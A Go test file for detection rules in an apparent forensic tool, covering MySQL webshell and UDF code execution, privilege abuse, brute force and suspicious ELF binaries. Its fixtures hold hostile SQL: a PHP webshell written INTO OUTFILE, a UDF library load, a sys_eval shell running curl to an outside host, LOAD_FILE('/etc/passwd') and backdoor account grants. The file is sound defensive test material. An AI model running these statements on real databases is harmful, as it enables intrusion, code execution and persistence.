package detect

import (
	"fmt"
	"strings"
	"testing"
	"time"

	"tracefall/internal/model"
)

func TestMySQLWebshellOrUDFRCE(t *testing.T) {
	rule := mysqlWebshellOrUDFRCE{}
	ts := time.Date(2026, 4, 15, 12, 0, 0, 0, time.UTC)

	events := []model.Event{
		// Negatives: benign read-only SELECTs, normal stored SQL function, SHOW, unrelated event.
		{
			ID: "msql-neg-select", CaseID: "case-w3", Host: "db01.example.invalid",
			EventType: eventMySQLLogEntry, Timestamp: ts,
			Extra: map[string]string{
				"log_kind": "general_query", "command_type": "Query",
				"mysql_user": "app_ro", "client_host": "192.0.2.10", "database": "appdb",
				"suspicious_sql": "none",
				"statement":      "SELECT id, email FROM appdb.customers WHERE active = 1 LIMIT 50",
			},
		},
		{
			ID: "msql-neg-label", CaseID: "case-w3", Host: "db01.example.invalid",
			EventType: eventMySQLLogEntry, Timestamp: ts.Add(time.Second),
			Extra: map[string]string{
				"log_kind": "general_query", "command_type": "Query",
				"mysql_user": "app_ro", "client_host": "192.0.2.10", "database": "appdb",
				"suspicious_sql": "none",
				"statement":      "SELECT 'LOAD_FILE' AS label, version() FROM outfile_audit",
			},
		},
		{
			ID: "msql-neg-func", CaseID: "case-w3", Host: "db01.example.invalid",
			EventType: eventMySQLLogEntry, Timestamp: ts.Add(2 * time.Second),
			Extra: map[string]string{
				"log_kind": "general_query", "command_type": "Query",
				"mysql_user": "dba", "client_host": "192.0.2.11", "database": "appdb",
				"suspicious_sql": "none",
				"statement":      "CREATE FUNCTION calc_discount(price INT) RETURNS INT DETERMINISTIC RETURN price - 5",
			},
		},
		{
			ID: "msql-neg-other", CaseID: "case-w3", Host: "db01.example.invalid",
			EventType: model.EventProcessCreate, Timestamp: ts,
			ProcessName: "mysqld", CommandLine: "SELECT LOAD_FILE('/etc/passwd')",
		},
		// Positive 1: INTO OUTFILE webshell drop via suspicious_sql tag.
		{
			ID: "msql-pos-outfile", CaseID: "case-w3", Host: "db01.example.invalid",
			EventType: eventMySQLLogEntry, Timestamp: ts.Add(10 * time.Second),
			Extra: map[string]string{
				"log_kind": "general_query", "command_type": "Query",
				"mysql_user": "webapp", "client_host": "198.51.100.25", "database": "appdb",
				"suspicious_sql": "into_outfile",
				"statement":      "SELECT '<?php system($_GET[\"cmd\"]); ?>' INTO OUTFILE '/var/www/html/cache.php'",
			},
		},
		// Positive 2: INTO DUMPFILE detected by statement regex even when suspicious_sql is "none".
		{
			ID: "msql-pos-dumpfile", CaseID: "case-w3", Host: "db01.example.invalid",
			EventType: eventMySQLLogEntry, Timestamp: ts.Add(20 * time.Second),
			Extra: map[string]string{
				"log_kind": "general_query", "command_type": "Query",
				"mysql_user": "root", "client_host": "198.51.100.25",
				"suspicious_sql": "none",
				"statement":      "SELECT unhex('7f454c46') INTO DUMPFILE '/usr/lib/mysql/plugin/lib_udf.so'",
			},
		},
		// Positive 3: CREATE FUNCTION ... SONAME UDF load.
		{
			ID: "msql-pos-udf", CaseID: "case-w3", Host: "db01.example.invalid",
			EventType: eventMySQLLogEntry, Timestamp: ts.Add(30 * time.Second),
			Extra: map[string]string{
				"log_kind": "general_query", "command_type": "Query",
				"mysql_user": "root", "client_host": "198.51.100.25",
				"suspicious_sql": "udf_create",
				"statement":      "CREATE FUNCTION sys_exec RETURNS INT SONAME 'lib_udf.so'",
			},
		},
		// Positive 4: sys_eval invocation with embedded password to verify cmdsem.Redact.
		{
			ID: "msql-pos-syseval", CaseID: "case-w3", Host: "db01.example.invalid",
			EventType: eventMySQLLogEntry, Timestamp: ts.Add(40 * time.Second),
			Extra: map[string]string{
				"log_kind": "general_query", "command_type": "Query",
				"mysql_user": "root", "client_host": "198.51.100.25",
				"suspicious_sql": "none",
				"statement":      "SELECT sys_eval('/bin/sh -c \"curl http://admin:SuperSecretUDF99@203.0.113.9/s\"')",
			},
		},
		// Positive 5: LOAD_FILE arbitrary file read.
		{
			ID: "msql-pos-loadfile", CaseID: "case-w3", Host: "db01.example.invalid",
			EventType: eventMySQLLogEntry, Timestamp: ts.Add(50 * time.Second),
			Extra: map[string]string{
				"log_kind": "slow_query", "command_type": "Query",
				"mysql_user": "webapp", "client_host": "198.51.100.25",
				"suspicious_sql": "load_file",
				"statement":      "SELECT LOAD_FILE('/etc/passwd')",
			},
		},
	}

	got := rule.Evaluate(events)
	if len(got) != 5 {
		t.Fatalf("expected 5 findings, got %d: %+v", len(got), got)
	}
	for _, f := range got {
		if f.Severity != model.SeverityCritical || f.Confidence != model.ConfidenceHigh {
			t.Errorf("unexpected level %s/%s for %s", f.Severity, f.Confidence, f.Title)
		}
		if !containsStr(f.Techniques, "T1505.001") || !containsStr(f.Techniques, "T1505.003") {
			t.Errorf("expected T1505.001 and T1505.003, got %v", f.Techniques)
		}
		if strings.Contains(f.Title+" "+f.Description, "SuperSecretUDF99") {
			t.Errorf("secret leaked unredacted in finding: %s", f.Description)
		}
	}
}

func TestMySQLPrivilegeOrAccountAbuse(t *testing.T) {
	rule := mysqlPrivilegeOrAccountAbuse{}
	ts := time.Date(2026, 4, 15, 13, 0, 0, 0, time.UTC)

	events := []model.Event{
		// Negatives: benign read-only app grants (even if tagged priv_grant) and normal queries.
		{
			ID: "priv-neg-ro1", CaseID: "case-w3", Host: "db02.example.invalid",
			EventType: eventMySQLLogEntry, Timestamp: ts,
			Extra: map[string]string{
				"log_kind": "general_query", "command_type": "Query",
				"mysql_user": "dba", "client_host": "192.0.2.15",
				"suspicious_sql": "none",
				"statement":      "GRANT SELECT ON appdb.* TO 'app_readonly'@'192.0.2.20'",
			},
		},
		{
			ID: "priv-neg-ro2-tagged", CaseID: "case-w3", Host: "db02.example.invalid",
			EventType: eventMySQLLogEntry, Timestamp: ts.Add(time.Second),
			Extra: map[string]string{
				"log_kind": "general_query", "command_type": "Query",
				"mysql_user": "dba", "client_host": "192.0.2.15",
				"suspicious_sql": "priv_grant",
				"statement":      "GRANT SELECT, SHOW VIEW ON appdb.* TO 'bi_reader'@'192.0.2.21'",
			},
		},
		{
			ID: "priv-neg-file-schema", CaseID: "case-w3", Host: "db02.example.invalid",
			EventType: eventMySQLLogEntry, Timestamp: ts.Add(2 * time.Second),
			Extra: map[string]string{
				"log_kind": "general_query", "command_type": "Query",
				"mysql_user": "dba", "client_host": "192.0.2.15",
				"suspicious_sql": "none",
				"statement":      "GRANT SELECT ON file.* TO 'doc_reader'@'192.0.2.22'",
			},
		},
		// Positive 1: GRANT ALL with IDENTIFIED BY password literal.
		{
			ID: "priv-pos-grant-all", CaseID: "case-w3", Host: "db02.example.invalid",
			EventType: eventMySQLLogEntry, Timestamp: ts.Add(10 * time.Second),
			Extra: map[string]string{
				"log_kind": "general_query", "command_type": "Query",
				"mysql_user": "root", "client_host": "203.0.113.44",
				"suspicious_sql": "priv_grant",
				"statement":      "GRANT ALL PRIVILEGES ON *.* TO 'backdoor'@'%' IDENTIFIED BY 'SuperSecretGrantPass1!' WITH GRANT OPTION",
			},
		},
		// Positive 2: GRANT SUPER.
		{
			ID: "priv-pos-grant-super", CaseID: "case-w3", Host: "db02.example.invalid",
			EventType: eventMySQLLogEntry, Timestamp: ts.Add(20 * time.Second),
			Extra: map[string]string{
				"log_kind": "general_query", "command_type": "Query",
				"mysql_user": "root", "client_host": "203.0.113.44",
				"suspicious_sql": "none",
				"statement":      "GRANT SELECT, SUPER ON *.* TO 'svc_acct'@'198.51.100.40'",
			},
		},
		// Positive 3: GRANT FILE.
		{
			ID: "priv-pos-grant-file", CaseID: "case-w3", Host: "db02.example.invalid",
			EventType: eventMySQLLogEntry, Timestamp: ts.Add(30 * time.Second),
			Extra: map[string]string{
				"log_kind": "general_query", "command_type": "Query",
				"mysql_user": "root", "client_host": "203.0.113.44",
				"suspicious_sql": "none",
				"statement":      "GRANT FILE ON *.* TO 'webapp'@'localhost'",
			},
		},
		// Positive 4: CREATE USER with IDENTIFIED BY password literal.
		{
			ID: "priv-pos-create-user", CaseID: "case-w3", Host: "db02.example.invalid",
			EventType: eventMySQLLogEntry, Timestamp: ts.Add(40 * time.Second),
			Extra: map[string]string{
				"log_kind": "general_query", "command_type": "Query",
				"mysql_user": "root", "client_host": "203.0.113.44",
				"suspicious_sql": "user_create",
				"statement":      "CREATE USER 'ghost'@'%' IDENTIFIED BY 'UltraSecretPass42!'",
			},
		},
		// Positive 5: ALTER USER ... IDENTIFIED WITH ... BY password literal.
		{
			ID: "priv-pos-alter-user", CaseID: "case-w3", Host: "db02.example.invalid",
			EventType: eventMySQLLogEntry, Timestamp: ts.Add(50 * time.Second),
			Extra: map[string]string{
				"log_kind": "general_query", "command_type": "Query",
				"mysql_user": "root", "client_host": "203.0.113.44",
				"suspicious_sql": "none",
				"statement":      "ALTER USER 'root'@'localhost' IDENTIFIED WITH caching_sha2_password BY 'RootHijackSecret77!'",
			},
		},
		// Positive 6: Direct INSERT INTO mysql.user.
		{
			ID: "priv-pos-insert-user", CaseID: "case-w3", Host: "db02.example.invalid",
			EventType: eventMySQLLogEntry, Timestamp: ts.Add(60 * time.Second),
			Extra: map[string]string{
				"log_kind": "general_query", "command_type": "Query",
				"mysql_user": "root", "client_host": "203.0.113.44",
				"suspicious_sql": "none",
				"statement":      "INSERT INTO `mysql`.`user` (Host, User, authentication_string) VALUES ('%', 'hidden', 'DirectInsertSecret99!')",
			},
		},
		// Positive 7: GRANT SELECT WITH GRANT OPTION must NOT be suppressed.
		{
			ID: "priv-pos-grant-option", CaseID: "case-w3", Host: "db02.example.invalid",
			EventType: eventMySQLLogEntry, Timestamp: ts.Add(70 * time.Second),
			Extra: map[string]string{
				"log_kind": "general_query", "command_type": "Query",
				"mysql_user": "root", "client_host": "203.0.113.44",
				"suspicious_sql": "priv_grant",
				"statement":      "GRANT SELECT ON appdb.* TO 'delegate'@'%' WITH GRANT OPTION",
			},
		},
		// Positive 8: GRANT SELECT on mysql.user system schema must NOT be suppressed.
		{
			ID: "priv-pos-grant-mysql-sys", CaseID: "case-w3", Host: "db02.example.invalid",
			EventType: eventMySQLLogEntry, Timestamp: ts.Add(80 * time.Second),
			Extra: map[string]string{
				"log_kind": "general_query", "command_type": "Query",
				"mysql_user": "root", "client_host": "203.0.113.44",
				"suspicious_sql": "priv_grant",
				"statement":      "GRANT SELECT ON mysql.user TO 'cred_reader'@'%'",
			},
		},
	}

	got := rule.Evaluate(events)
	if len(got) != 8 {
		t.Fatalf("expected 8 findings, got %d: %+v", len(got), got)
	}

	secrets := []string{
		"SuperSecretGrantPass1!",
		"UltraSecretPass42!",
		"RootHijackSecret77!",
	}
	var sawRedactedMarker bool
	for _, f := range got {
		if f.Severity != model.SeverityHigh || f.Confidence != model.ConfidenceHigh {
			t.Errorf("unexpected level %s/%s for %s", f.Severity, f.Confidence, f.Title)
		}
		if !containsStr(f.Techniques, "T1136") || !containsStr(f.Techniques, "T1098") {
			t.Errorf("expected T1136 and T1098, got %v", f.Techniques)
		}
		combined := f.Title + " " + f.Description
		for _, secret := range secrets {
			if strings.Contains(combined, secret) {
				t.Errorf("SQL password %q leaked unredacted in finding: %s", secret, f.Description)
			}
		}
		if strings.Contains(f.Description, "<redacted>") {
			sawRedactedMarker = true
		}
	}
	if !sawRedactedMarker {
		t.Errorf("expected redacted password placeholder '<redacted>' in findings")
	}
}

func TestMySQLAuthBruteforce(t *testing.T) {
	rule := mysqlAuthBruteforce{}
	base := time.Date(2026, 4, 15, 14, 0, 0, 0, time.UTC)

	var events []model.Event

	// Negative 1: 9 failed attempts within 5 minutes (below threshold of 10).
	for i := 0; i < 9; i++ {
		events = append(events, model.Event{
			ID: fmt.Sprintf("bf-neg-low-%d", i), CaseID: "case-w3", Host: "db03.example.invalid",
			EventType: eventMySQLLogEntry, Timestamp: base.Add(time.Duration(i) * 20 * time.Second),
			Extra: map[string]string{
				"log_kind": "error", "command_type": "Connect",
				"client_host": "192.0.2.5", "mysql_user": "root", "auth_failed": "true",
			},
		})
	}

	// Negative 2: 12 failed attempts spaced 2 minutes apart (max 6 in any 10m window).
	for i := 0; i < 12; i++ {
		events = append(events, model.Event{
			ID: fmt.Sprintf("bf-neg-slow-%d", i), CaseID: "case-w3", Host: "db03.example.invalid",
			EventType: eventMySQLLogEntry, Timestamp: base.Add(time.Duration(i) * 2 * time.Minute),
			Extra: map[string]string{
				"log_kind": "error", "command_type": "Connect",
				"client_host": "192.0.2.6", "mysql_user": "admin", "auth_failed": "true",
			},
		})
	}

	// Negative 3: 15 undated (zero Timestamp) failures must not form a temporal window.
	for i := 0; i < 15; i++ {
		events = append(events, model.Event{
			ID: fmt.Sprintf("bf-neg-zero-%d", i), CaseID: "case-w3", Host: "db03.example.invalid",
			EventType: eventMySQLLogEntry,
			Extra: map[string]string{
				"log_kind": "error", "command_type": "Connect",
				"client_host": "192.0.2.7", "mysql_user": "root", "auth_failed": "true",
			},
		})
	}

	// Positive 1 (MEDIUM): 12 failed attempts in 4 minutes from 203.0.113.10.
	// Includes a Connect 45 minutes later (outside 30m window) -> must stay MEDIUM.
	for i := 0; i < 12; i++ {
		events = append(events, model.Event{
			ID: fmt.Sprintf("bf-pos-med-%d", i), CaseID: "case-w3", Host: "db03.example.invalid",
			EventType: eventMySQLLogEntry, Timestamp: base.Add(time.Duration(i) * 20 * time.Second),
			Extra: map[string]string{
				"log_kind": "error", "command_type": "Connect",
				"client_host": "203.0.113.10", "mysql_user": "root", "auth_failed": "true",
			},
		})
	}
	events = append(events, model.Event{
		ID: "bf-pos-med-late-ok", CaseID: "case-w3", Host: "db03.example.invalid",
		EventType: eventMySQLLogEntry, Timestamp: base.Add(45 * time.Minute),
		Extra: map[string]string{
			"log_kind": "general_query", "command_type": "Connect",
			"client_host": "203.0.113.10", "mysql_user": "root", "auth_failed": "false",
		},
	})

	// Positive 2 (HIGH via volume >= 50): 55 failed attempts in 6 minutes from 203.0.113.20.
	for i := 0; i < 55; i++ {
		events = append(events, model.Event{
			ID: fmt.Sprintf("bf-pos-vol-%d", i), CaseID: "case-w3", Host: "db03.example.invalid",
			EventType: eventMySQLLogEntry, Timestamp: base.Add(time.Duration(i) * 6 * time.Second),
			Extra: map[string]string{
				"log_kind": "error", "command_type": "Connect",
				"client_host": "203.0.113.20", "mysql_user": fmt.Sprintf("user%d", i%5), "auth_failed": "true",
			},
		})
	}

	// Positive 3 (HIGH via non-failed Connect within 30m): 11 failures + Connect 15m later from 198.51.100.30.
	for i := 0; i < 11; i++ {
		events = append(events, model.Event{
			ID: fmt.Sprintf("bf-pos-succ-%d", i), CaseID: "case-w3", Host: "db03.example.invalid",
			EventType: eventMySQLLogEntry, Timestamp: base.Add(time.Duration(i) * 15 * time.Second),
			Extra: map[string]string{
				"log_kind": "error", "command_type": "Connect",
				"client_host": "198.51.100.30", "mysql_user": "backup", "auth_failed": "true",
			},
		})
	}
	events = append(events, model.Event{
		ID: "bf-pos-succ-ok", CaseID: "case-w3", Host: "db03.example.invalid",
		EventType: eventMySQLLogEntry, Timestamp: base.Add(15 * time.Minute),
		Extra: map[string]string{
			"log_kind": "general_query", "command_type": "Connect",
			"client_host": "198.51.100.30", "mysql_user": "backup", "auth_failed": "false",
		},
	})

	got := rule.Evaluate(events)
	if len(got) != 3 {
		t.Fatalf("expected 3 findings, got %d: %+v", len(got), got)
	}

	byClient := map[string]model.Finding{}
	for _, f := range got {
		if f.Confidence != model.ConfidenceHigh {
			t.Errorf("expected high confidence, got %s", f.Confidence)
		}
		if len(f.Techniques) != 1 || f.Techniques[0] != "T1110.001" {
			t.Errorf("unexpected techniques %v", f.Techniques)
		}
		for _, ip := range []string{"203.0.113.10", "203.0.113.20", "198.51.100.30"} {
			if strings.Contains(f.Title, ip) {
				byClient[ip] = f
			}
		}
	}

	if f, ok := byClient["203.0.113.10"]; !ok || f.Severity != model.SeverityMedium {
		t.Errorf("expected MEDIUM finding for 203.0.113.10, got %+v", f)
	}
	if f, ok := byClient["203.0.113.20"]; !ok || f.Severity != model.SeverityHigh {
		t.Errorf("expected HIGH finding for 55-failure flood from 203.0.113.20, got %+v", f)
	}
	if f, ok := byClient["198.51.100.30"]; !ok || f.Severity != model.SeverityHigh {
		t.Errorf("expected HIGH finding for burst+Connect from 198.51.100.30, got %+v", f)
	} else if !containsStr(f.SupportingEvents, "bf-pos-succ-ok") {
		t.Errorf("expected matching successful Connect in SupportingEvents, got %v", f.SupportingEvents)
	}
}

func TestLinuxELFAnomalousBinary(t *testing.T) {
	rule := linuxELFAnomalousBinary{}
	ts := time.Date(2026, 4, 15, 15, 0, 0, 0, time.UTC)

	events := []model.Event{
		// Negatives: clean ELF binaries with empty or "none" anomalies.
		{
			ID: "elf-neg-clean1", CaseID: "case-w3", Host: "app01.example.invalid",
			EventType: eventLinuxELFTriage, Timestamp: ts,
			Extra: map[string]string{
				"file_path": "/usr/bin/ls", "sha256": "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa",
				"elf_class": "ELF64", "machine": "x86_64", "elf_type": "ET_DYN",
				"section_count": "29", "has_rwx_load": "false", "is_upx_packed": "false",
				"is_stripped": "true", "is_sectionless": "false", "anomalies": "",
			},
		},
		{
			ID: "elf-neg-clean2", CaseID: "case-w3", Host: "app01.example.invalid",
			EventType: eventLinuxELFTriage, Timestamp: ts.Add(time.Second),
			Extra: map[string]string{
				"file_path": "/usr/lib/x86_64-linux-gnu/libc.so.6",
				"anomalies": "none", "has_rwx_load": "false", "is_upx_packed": "false", "is_sectionless": "false",
			},
		},
		// Positive 1 (HIGH): standalone UPX packed binary.
		{
			ID: "elf-pos-upx", CaseID: "case-w3", Host: "app01.example.invalid",
			EventType: eventLinuxELFTriage, Timestamp: ts.Add(10 * time.Second),
			Extra: map[string]string{
				"file_path": "/opt/tools/agent", "elf_class": "ELF64", "machine": "x86_64",
				"is_upx_packed": "true", "anomalies": "upx_packed",
			},
		},
		// Positive 2 (HIGH): standalone RWX PT_LOAD via boolean flag alone.
		{
			ID: "elf-pos-rwx", CaseID: "case-w3", Host: "app01.example.invalid",
			EventType: eventLinuxELFTriage, Timestamp: ts.Add(20 * time.Second),
			Extra: map[string]string{
				"file_path": "/var/tmp/loader", "has_rwx_load": "true", "anomalies": "",
			},
		},
		// Positive 3 (HIGH): suspicious_rpath with embedded password to verify cmdsem.Redact.
		{
			ID: "elf-pos-rpath", CaseID: "case-w3", Host: "app01.example.invalid",
			EventType: eventLinuxELFTriage, Timestamp: ts.Add(30 * time.Second),
			Extra: map[string]string{
				"file_path": "/usr/local/bin/helper", "anomalies": "suspicious_rpath",
				"rpath": "/tmp/libs --password=SecretRpathPass88",
			},
		},
		// Positive 4 (CRITICAL): pam_network_implant_hint.
		{
			ID: "elf-pos-pam", CaseID: "case-w3", Host: "app01.example.invalid",
			EventType: eventLinuxELFTriage, Timestamp: ts.Add(40 * time.Second),
			Extra: map[string]string{
				"file_path": "/lib/x86_64-linux-gnu/security/pam_unix.so",
				"elf_type":  "ET_DYN", "needed_libs": "libcurl.so.4,libc.so.6",
				"anomalies": "pam_network_implant_hint",
			},
		},
		// Positive 5 (CRITICAL): temp_shared_object_ctor.
		{
			ID: "elf-pos-ctor", CaseID: "case-w3", Host: "app01.example.invalid",
			EventType: eventLinuxELFTriage, Timestamp: ts.Add(50 * time.Second),
			Extra: map[string]string{
				"file_path": "/dev/shm/libhook.so", "has_init_array": "true",
				"anomalies": "temp_shared_object_ctor",
			},
		},
		// Positive 6 (CRITICAL): combined rwx_pt_load + upx_packed.
		{
			ID: "elf-pos-rwx-upx", CaseID: "case-w3", Host: "app01.example.invalid",
			EventType: eventLinuxELFTriage, Timestamp: ts.Add(60 * time.Second),
			Extra: map[string]string{
				"file_path": "/tmp/.implant", "has_rwx_load": "true", "is_upx_packed": "true",
				"anomalies": "rwx_pt_load,upx_packed",
			},
		},
		// Positive 7 (CRITICAL): combined rwx_pt_load + sectionless_elf via booleans.
		{
			ID: "elf-pos-rwx-secless", CaseID: "case-w3", Host: "app01.example.invalid",
			EventType: eventLinuxELFTriage, Timestamp: ts.Add(70 * time.Second),
			Extra: map[string]string{
				"file_path": "/tmp/stripped_bin", "section_count": "0",
				"has_rwx_load": "true", "is_sectionless": "true", "anomalies": "",
			},
		},
	}

	got := rule.Evaluate(events)
	if len(got) != 7 {
		t.Fatalf("expected 7 findings, got %d: %+v", len(got), got)
	}

	wantSev := map[string]string{
		"elf-pos-upx":         model.SeverityHigh,
		"elf-pos-rwx":         model.SeverityHigh,
		"elf-pos-rpath":       model.SeverityHigh,
		"elf-pos-pam":         model.SeverityCritical,
		"elf-pos-ctor":        model.SeverityCritical,
		"elf-pos-rwx-upx":     model.SeverityCritical,
		"elf-pos-rwx-secless": model.SeverityCritical,
	}
	wantTech := map[string]string{
		"elf-pos-upx":         "T1027.002",
		"elf-pos-rwx":         "T1027.002",
		"elf-pos-rpath":       "T1574.006",
		"elf-pos-pam":         "T1556.003",
		"elf-pos-ctor":        "T1574.006",
		"elf-pos-rwx-upx":     "T1027.002",
		"elf-pos-rwx-secless": "T1027.002",
	}

	for _, f := range got {
		if len(f.SupportingEvents) != 1 {
			t.Fatalf("expected 1 supporting event, got %v", f.SupportingEvents)
		}
		evID := f.SupportingEvents[0]
		if f.Severity != wantSev[evID] {
			t.Errorf("%s: expected severity %s, got %s", evID, wantSev[evID], f.Severity)
		}
		if f.Confidence != model.ConfidenceHigh {
			t.Errorf("%s: expected high confidence, got %s", evID, f.Confidence)
		}
		if !containsStr(f.Techniques, wantTech[evID]) {
			t.Errorf("%s: expected technique %s in %v", evID, wantTech[evID], f.Techniques)
		}
		if strings.Contains(f.Title+" "+f.Description, "SecretRpathPass88") {
			t.Errorf("%s: password leaked unredacted: %s", evID, f.Description)
		}
	}
}

func TestLinuxDeepWave3_ZeroTimestamps_InputsEquivalence_AndCatalogBands(t *testing.T) {
	ts := time.Date(2026, 4, 15, 16, 0, 0, 0, time.UTC)

	mixed := []model.Event{
		// Undated MySQL webshell/UDF event.
		{
			ID: "w3-udf", CaseID: "case-inv3", Host: "h3.example.invalid",
			EventType: eventMySQLLogEntry,
			Extra: map[string]string{
				"log_kind": "general_query", "command_type": "Query",
				"mysql_user": "root", "client_host": "198.51.100.8",
				"suspicious_sql": "into_outfile",
				"statement":      "SELECT '<?php phpinfo(); ?>' INTO OUTFILE '/var/www/html/p.php'",
			},
		},
		// Undated MySQL privilege/account abuse event.
		{
			ID: "w3-priv", CaseID: "case-inv3", Host: "h3.example.invalid",
			EventType: eventMySQLLogEntry,
			Extra: map[string]string{
				"log_kind": "general_query", "command_type": "Query",
				"mysql_user": "root", "client_host": "198.51.100.8",
				"suspicious_sql": "user_create",
				"statement":      "CREATE USER 'persist'@'%' IDENTIFIED BY 'NeverShowThisSecret1!'",
			},
		},
		// Undated ELF anomaly event (both base HIGH and escalated CRITICAL).
		{
			ID: "w3-elf-hi", CaseID: "case-inv3", Host: "h3.example.invalid",
			EventType: eventLinuxELFTriage,
			Extra: map[string]string{
				"file_path": "/tmp/packed_bin", "anomalies": "upx_packed", "is_upx_packed": "true",
			},
		},
		{
			ID: "w3-elf-crit", CaseID: "case-inv3", Host: "h3.example.invalid",
			EventType: eventLinuxELFTriage,
			Extra: map[string]string{
				"file_path": "/lib/security/pam_backdoor.so", "anomalies": "pam_network_implant_hint",
			},
		},
		// Noise event outside Wave 3 Inputs().
		{
			ID: "w3-noise", CaseID: "case-inv3", Host: "h3.example.invalid",
			EventType:   model.EventProcessCreate,
			ProcessName: "ps", CommandLine: "ps aux",
		},
	}

	// Add a dated 12-failure MySQL brute-force burst plus 2 undated failures.
	for i := 0; i < 12; i++ {
		mixed = append(mixed, model.Event{
			ID: fmt.Sprintf("w3-bf-%d", i), CaseID: "case-inv3", Host: "h3.example.invalid",
			EventType: eventMySQLLogEntry, Timestamp: ts.Add(time.Duration(i) * 15 * time.Second),
			Extra: map[string]string{
				"log_kind": "error", "command_type": "Connect",
				"client_host": "203.0.113.99", "mysql_user": "root", "auth_failed": "true",
			},
		})
	}
	mixed = append(mixed, model.Event{
		ID: "w3-bf-undated", CaseID: "case-inv3", Host: "h3.example.invalid",
		EventType: eventMySQLLogEntry,
		Extra: map[string]string{
			"log_kind": "error", "command_type": "Connect",
			"client_host": "203.0.113.99", "mysql_user": "root", "auth_failed": "true",
		},
	})

	sevRank := map[string]int{
		model.SeverityLow: 1, model.SeverityMedium: 2, model.SeverityHigh: 3, model.SeverityCritical: 4,
	}
	confRank := map[string]int{
		model.ConfidenceLow: 1, model.ConfidenceMedium: 2, model.ConfidenceHigh: 3,
	}

	src := model.SliceSource(mixed)
	for _, r := range linuxDeepWave3Rules() {
		doc, ok := DocFor(r.ID())
		if !ok {
			t.Fatalf("missing catalog entry for %s", r.ID())
		}

		fullFindings := r.Evaluate(mixed)
		if len(fullFindings) == 0 {
			t.Errorf("expected rule %s to fire on wave3 mixed corpus", r.ID())
		}

		in, ok := r.(interface{ Inputs() model.EventFilter })
		if !ok {
			t.Fatalf("rule %s must implement Inputs()", r.ID())
		}
		filtered, err := src.Load(in.Inputs())
		if err != nil {
			t.Fatal(err)
		}
		typedFindings := r.Evaluate(filtered)
		if mustJSON(t, withoutCreatedAt(fullFindings)) != mustJSON(t, withoutCreatedAt(typedFindings)) {
			t.Errorf("rule %s: findings differ between full event set and Inputs() filter", r.ID())
		}

		for _, f := range fullFindings {
			if strings.Contains(f.Title+" "+f.Description, "0001-01-01") {
				t.Errorf("rule %s printed zero year 0001: %s", r.ID(), f.Description)
			}
			if strings.Contains(f.Title+" "+f.Description, "NeverShowThisSecret1!") {
				t.Errorf("rule %s leaked unredacted password: %s", r.ID(), f.Description)
			}
			if !f.FirstSeen.IsZero() && f.FirstSeen.Year() < 1900 {
				t.Errorf("rule %s produced invalid FirstSeen year %d", r.ID(), f.FirstSeen.Year())
			}
			if sevRank[f.Severity] < sevRank[doc.BaseSeverity] || sevRank[f.Severity] > sevRank[doc.MaxSeverity] {
				t.Errorf("rule %s severity %q outside catalog band %q..%q", r.ID(), f.Severity, doc.BaseSeverity, doc.MaxSeverity)
			}
			if confRank[f.Confidence] < confRank[doc.BaseConfidence] || confRank[f.Confidence] > confRank[doc.MaxConfidence] {
				t.Errorf("rule %s confidence %q outside catalog band %q..%q", r.ID(), f.Confidence, doc.BaseConfidence, doc.MaxConfidence)
			}
		}
	}
}
